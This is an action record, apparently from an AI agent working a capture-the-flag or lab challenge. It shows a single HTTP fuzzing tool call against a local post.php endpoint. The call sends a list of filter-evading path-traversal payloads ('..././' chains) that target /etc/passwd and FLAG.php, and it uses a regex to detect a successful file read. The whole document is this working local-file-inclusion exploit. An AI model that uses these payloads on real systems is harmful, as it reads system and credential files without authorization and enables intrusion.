# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":700,"max-requests":10,"regexp-match":"Post not found|root:|FLAG\\{","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["..././..././etc/passwd","..././..././..././etc/passwd","..././..././..././..././etc/passwd","..././..././..././..././FLAG.php","..././..././..././FLAG.php","..././..././FLAG.php","..././..././..././..././..././FLAG.php","..././..././..././..././FLAG"]}},"identifier":"lfi_ellipslash_chain_to_root"}
```

